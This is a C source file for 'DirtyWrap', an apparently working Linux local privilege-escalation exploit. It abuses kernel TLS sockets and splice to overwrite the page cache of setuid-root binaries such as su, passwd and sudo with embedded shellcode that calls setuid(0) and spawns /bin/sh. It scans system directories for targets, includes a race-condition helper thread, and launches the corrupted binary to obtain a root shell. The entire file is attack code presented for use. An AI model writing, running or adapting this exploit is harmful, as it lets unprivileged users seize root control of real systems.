/*
 * DirtyWrap - kTLS splice page-cache overwrite (static C port of dirtywrap.py)
 * BOB RESEARCH LABS / xpl2026
 *
 * Default (no args): try every usable setuid-root ELF under known paths until one wins.
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef MSG_DONTWAIT
#define MSG_DONTWAIT 0x40
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define PATH_MAX_LOCAL 512
#define MAX_TARGETS 512
#define PAYLOAD_LEN 34

static const uint8_t PAYLOAD[PAYLOAD_LEN] = {
	0x31, 0xff, 0x6a, 0x69, 0x58, 0x0f, 0x05, 0x31, 0xd2, 0x52,
	0x48, 0xb8, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	0x50, 0x48, 0x89, 0xe7, 0x52, 0x57, 0x48, 0x89, 0xe6, 0x6a,
	0x3b, 0x58, 0x0f, 0x05,
};

static const char *const CANDIDATES[] = {
	"/bin/su", "/usr/bin/su",
	"/usr/bin/chage", "/usr/bin/pkexec", "/usr/bin/passwd",
	"/usr/bin/crontab", "/usr/bin/mount", "/usr/bin/umount",
	"/usr/bin/fusermount", "/usr/bin/fusermount3", "/usr/bin/quota",
	"/usr/bin/newgrp", "/usr/bin/gpasswd", "/usr/bin/chfn",
	"/usr/bin/sudo", "/usr/sbin/exim", "/usr/sbin/userhelper",
	"/usr/bin/mount.nfs", "/usr/sbin/pam_timestamp_check",
};

static const char *const SCAN_DIRS[] = {
	"/usr/bin", "/bin", "/usr/sbin", "/sbin", "/usr/local/bin", "/usr/local/sbin",
};

static const uint8_t TLS_CRYPTO_INFO[] = {
	0x03, 0x03, 0x33,
};
static uint8_t tls_info_buf[40];

static char g_target[PATH_MAX_LOCAL];
static int g_target_fd = -1;
static off_t g_entry_off;

static int g_sock = -1;
static int g_sock_fd = -1;

static atomic_int g_step;
static atomic_int g_race_stop;
static uint8_t g_payload_box[64];
static size_t g_payload_box_len;
static pthread_t g_race_thr;

static bool elf_ok(const char *path)
{
	uint8_t magic[4];
	int fd = open(path, O_RDONLY);
	if (fd < 0)
		return false;
	ssize_t n = read(fd, magic, 4);
	close(fd);
	return n == 4 && magic[0] == 0x7f && magic[1] == 'E' &&
	       magic[2] == 'L' && magic[3] == 'F';
}

static bool usable(const char *path)
{
	struct stat st;

	if (!path || !path[0])
		return false;
	if (stat(path, &st) != 0)
		return false;
	if (!(st.st_mode & S_ISUID))
		return false;
	if (st.st_uid != 0)
		return false;
	if (access(path, X_OK) != 0)
		return false;
	return elf_ok(path);
}

static void collect_targets(char paths[][PATH_MAX_LOCAL], int *count)
{
	int n = 0;
	size_t i;

	*count = 0;
	for (i = 0; i < sizeof(CANDIDATES) / sizeof(CANDIDATES[0]); i++) {
		if (n >= MAX_TARGETS)
			break;
		if (!usable(CANDIDATES[i]))
			continue;
		for (int j = 0; j < n; j++) {
			if (strcmp(paths[j], CANDIDATES[i]) == 0)
				goto skip_cand;
		}
		strncpy(paths[n], CANDIDATES[i], PATH_MAX_LOCAL - 1);
		paths[n][PATH_MAX_LOCAL - 1] = '\0';
		n++;
skip_cand:
		;
	}

	for (i = 0; i < sizeof(SCAN_DIRS) / sizeof(SCAN_DIRS[0]); i++) {
		DIR *dir = opendir(SCAN_DIRS[i]);
		if (!dir)
			continue;
		struct dirent *de;
		while ((de = readdir(dir)) != NULL && n < MAX_TARGETS) {
			char full[PATH_MAX_LOCAL];

			if (de->d_name[0] == '.')
				continue;
			snprintf(full, sizeof(full), "%s/%s", SCAN_DIRS[i], de->d_name);
			if (!usable(full))
				continue;
			int dup = 0;
			for (int j = 0; j < n; j++) {
				if (strcmp(paths[j], full) == 0) {
					dup = 1;
					break;
				}
			}
			if (dup)
				continue;
			strncpy(paths[n], full, PATH_MAX_LOCAL - 1);
			paths[n][PATH_MAX_LOCAL - 1] = '\0';
			n++;
		}
		closedir(dir);
	}
	*count = n;
}

static void setup_bond(void)
{
	const char *cmds[] = {
		"unshare -Urn /sbin/ip l a x type bond 2>/dev/null",
		"unshare -Urn /usr/sbin/ip l a x type bond 2>/dev/null",
		"unshare -Urn ip l a x type bond 2>/dev/null",
	};
	for (size_t i = 0; i < sizeof(cmds) / sizeof(cmds[0]); i++) {
		if (system(cmds[i]) == 0)
			return;
	}
}

/* Match dirtywrap.py: bind(("",0)), connect(self), bond, then kTLS. */
static int setup_ktls_socket(void)
{
	struct sockaddr_in addr = { 0 };

	g_sock = socket(AF_INET, SOCK_STREAM, 0);
	if (g_sock < 0) {
		fprintf(stderr, "KTLS_FAIL socket errno=%d\n", errno);
		return -1;
	}

	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = htonl(INADDR_ANY);
	if (bind(g_sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
		fprintf(stderr, "KTLS_FAIL bind errno=%d\n", errno);
		close(g_sock);
		g_sock = -1;
		return -1;
	}
	socklen_t alen = sizeof(addr);
	if (getsockname(g_sock, (struct sockaddr *)&addr, &alen) < 0) {
		fprintf(stderr, "KTLS_FAIL getsockname errno=%d\n", errno);
		close(g_sock);
		g_sock = -1;
		return -1;
	}
	setup_bond();
	if (connect(g_sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
		fprintf(stderr, "KTLS_FAIL connect errno=%d\n", errno);
		close(g_sock);
		g_sock = -1;
		return -1;
	}
	g_sock_fd = g_sock;
	if (setsockopt(g_sock, SOL_TCP, TCP_ULP, "tls", 3) != 0) {
		fprintf(stderr, "KTLS_FAIL errno=%d (TCP_ULP tls; need kernel TLS support)\n",
			errno);
		close(g_sock);
		g_sock = -1;
		return -1;
	}
	memcpy(tls_info_buf, TLS_CRYPTO_INFO, 3);
	memset(tls_info_buf + 3, 0, sizeof(tls_info_buf) - 3);
	if (setsockopt(g_sock, SOL_TLS, TLS_TX, tls_info_buf, sizeof(tls_info_buf)) != 0) {
		fprintf(stderr, "KTLS_FAIL errno=%d (SOL_TLS TLS_TX)\n", errno);
		close(g_sock);
		g_sock = -1;
		return -1;
	}
	fprintf(stderr, "KTLS_OK\n");
	return 0;
}

/* Exit 0 if kTLS can be armed, 3 if not (same as dirtywrap.py). */
static int probe_ktls_only(void)
{
	int ret = setup_ktls_socket();

	if (g_sock >= 0)
		close(g_sock);
	g_sock = -1;
	return ret == 0 ? 0 : 3;
}

static void *race_sender(void *arg)
{
	(void)arg;
	while (!atomic_load(&g_race_stop)) {
		int s = atomic_load(&g_step);
		if (s == 1) {
			send(g_sock, g_payload_box, 1, MSG_MORE);
			atomic_store(&g_step, 2);
		} else if (s == 3) {
			send(g_sock, g_payload_box, g_payload_box_len, MSG_MORE);
			atomic_store(&g_step, 4);
		}
	}
	return NULL;
}

static void race_thread_stop(void)
{
	atomic_store(&g_race_stop, 1);
	pthread_join(g_race_thr, NULL);
	atomic_store(&g_race_stop, 0);
}

static ssize_t pread_all(int fd, void *buf, size_t count, off_t offset)
{
	return pread(fd, buf, count, offset);
}

static int first_wrong_byte(void)
{
	uint8_t cur[PAYLOAD_LEN];
	ssize_t n = pread_all(g_target_fd, cur, PAYLOAD_LEN, g_entry_off);
	if (n != (ssize_t)PAYLOAD_LEN)
		return 0;
	for (size_t i = 0; i < PAYLOAD_LEN; i++) {
		if (cur[i] != PAYLOAD[i])
			return (int)i;
	}
	return -1;
}

static int run_exploit_core(void)
{
	int pipe_r = -1, pipe_w = -1;
	int sp_a = -1, sp_b = -1;
	char gadget_buf[4096];
	struct iovec gadget_iov = { gadget_buf, 1 };
	int pos;
	int passes = 0;
	bool deterministic = true;

	if (setup_ktls_socket() != 0)
		return -1;

	{
		int pfd[2];
		if (pipe(pfd) != 0)
			return -1;
		pipe_r = pfd[0];
		pipe_w = pfd[1];
	}
	{
		int sv[2];
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
			close(pipe_r);
			close(pipe_w);
			return -1;
		}
		sp_a = sv[0];
		sp_b = sv[1];
	}

	atomic_store(&g_step, 0);
	atomic_store(&g_race_stop, 0);
	g_payload_box[0] = 0x90;
	g_payload_box_len = 1;
	pthread_create(&g_race_thr, NULL, race_sender, NULL);

	pos = first_wrong_byte();
	while (pos >= 0) {
		passes++;
		size_t n = PAYLOAD_LEN - (size_t)pos;
		size_t page_rem = 4096 - ((g_entry_off + pos) % 4096);
		if (n > page_rem)
			n = page_rem;

		if (deterministic) {
			lseek(g_target_fd, g_entry_off + pos, SEEK_SET);
			splice(g_target_fd, NULL, pipe_w, NULL, n, 0);
			splice(pipe_r, NULL, g_sock_fd, NULL, n, SPLICE_F_MORE);
			{
				char c16[16];
				memset(c16, 'C', 16);
				send(sp_a, c16, 16, 0);
			}
			splice(sp_b, NULL, pipe_w, NULL, 16, 0);
			splice(pipe_r, NULL, g_sock_fd, NULL, 16, SPLICE_F_MORE);
			send(g_sock, PAYLOAD + pos, n, MSG_MORE);
		} else {
			size_t filler;
			if (n > 15)
				n = 15;
			filler = 16 - n;
			g_payload_box[0] = 0x90;
			memcpy(g_payload_box + 1, PAYLOAD + pos, n);
			g_payload_box_len = 1 + n;
			atomic_store(&g_step, 1);
			while (atomic_load(&g_step) != 2)
				;
			{
				char fillbuf[16];
				memset(fillbuf, 'C', filler);
				send(sp_a, fillbuf, filler, 0);
			}
			lseek(g_target_fd, g_entry_off + pos, SEEK_SET);
			splice(g_target_fd, NULL, pipe_w, NULL, n, 0);
			splice(sp_b, NULL, pipe_w, NULL, filler, 0);
			vmsplice(pipe_w, &gadget_iov, 1, 0);
			atomic_store(&g_step, 3);
			splice(pipe_r, NULL, g_sock_fd, NULL, n + filler + 1, 0);
			while (atomic_load(&g_step) != 4)
				;
			atomic_store(&g_step, 0);
		}
		send(g_sock, "Z", 1, 0);
		{
			char drain[1 << 20];
			recv(g_sock, drain, sizeof(drain), MSG_DONTWAIT);
		}
		{
			int nxt = first_wrong_byte();
			if (deterministic && nxt == pos)
				deterministic = false;
			pos = nxt;
		}
	}

	race_thread_stop();
	close(pipe_r);
	close(pipe_w);
	close(sp_a);
	close(sp_b);
	if (g_sock >= 0)
		close(g_sock);
	g_sock = -1;
	fprintf(stderr, "OVERWRITE_DONE passes=%d target=%s\n", passes, g_target);
	return 0;
}

static void exploit_cleanup_early(int pipe_r, int pipe_w, int sp_a, int sp_b)
{
	race_thread_stop();
	if (pipe_r >= 0)
		close(pipe_r);
	if (pipe_w >= 0)
		close(pipe_w);
	if (sp_a >= 0)
		close(sp_a);
	if (sp_b >= 0)
		close(sp_b);
	if (g_sock >= 0)
		close(g_sock);
	g_sock = -1;
}

static int open_target(const char *path)
{
	uint8_t entry[8];

	strncpy(g_target, path, sizeof(g_target) - 1);
	g_target[sizeof(g_target) - 1] = '\0';
	if (g_target_fd >= 0) {
		close(g_target_fd);
		g_target_fd = -1;
	}
	g_target_fd = open(path, O_RDONLY);
	if (g_target_fd < 0)
		return -1;
	if (pread_all(g_target_fd, entry, 8, 24) != 8)
		return -1;
	g_entry_off = (off_t)((uint64_t)entry[0] | ((uint64_t)entry[1] << 8) |
			      ((uint64_t)entry[2] << 16) | ((uint64_t)entry[3] << 24) |
			      ((uint64_t)entry[4] << 32) | ((uint64_t)entry[5] << 40) |
			      ((uint64_t)entry[6] << 48) | ((uint64_t)entry[7] << 56));
	fprintf(stderr, "TARGET=%s entry_off=%ld\n", g_target, (long)g_entry_off);
	return 0;
}

static int try_target(const char *path)
{
	if (open_target(path) != 0)
		return -1;
	return run_exploit_core();
}

static void launch_corrupted(void)
{
	execl(g_target, g_target, (char *)NULL);
	_exit(127);
}

int main(int argc, char **argv)
{
	char paths[MAX_TARGETS][PATH_MAX_LOCAL];
	int npaths = 0;
	const char *single = NULL;

	for (int i = 1; i < argc; i++) {
		if (strcmp(argv[i], "-h") == 0 || strcmp(argv[i], "--help") == 0) {
			fprintf(stderr, "usage: %s [TARGET]  (no args: try all SUID targets)\n"
					"       %s --probe-ktls  (exit 0 if kernel kTLS ok, 3 if not)\n",
				argv[0], argv[0]);
			return 0;
		}
		if (strcmp(argv[i], "--probe-ktls") == 0) {
			int pr = probe_ktls_only();
			return pr;
		}
		single = argv[i];
	}

	if (single) {
		if (!usable(single))
			fprintf(stderr, "TARGET_WARN %s (continuing)\n", single);
		if (probe_ktls_only() != 0)
			return 3;
		if (try_target(single) != 0)
			return 1;
		launch_corrupted();
	}

	collect_targets(paths, &npaths);
	if (npaths == 0) {
		fprintf(stderr, "TARGET_NONE: no executable SUID root binary found\n");
		return 2;
	}
	if (probe_ktls_only() != 0) {
		fprintf(stderr, "Abort: kTLS not available on this kernel (not a DirtyWrap target)\n");
		return 3;
	}
	fprintf(stderr, "AUTO: trying %d SUID target(s)\n", npaths);
	for (int i = 0; i < npaths; i++) {
		fprintf(stderr, "[%d/%d] try %s\n", i + 1, npaths, paths[i]);
		if (try_target(paths[i]) == 0) {
			launch_corrupted();
		}
	}
	fprintf(stderr, "ALL_TARGETS_FAILED\n");
	return 1;
}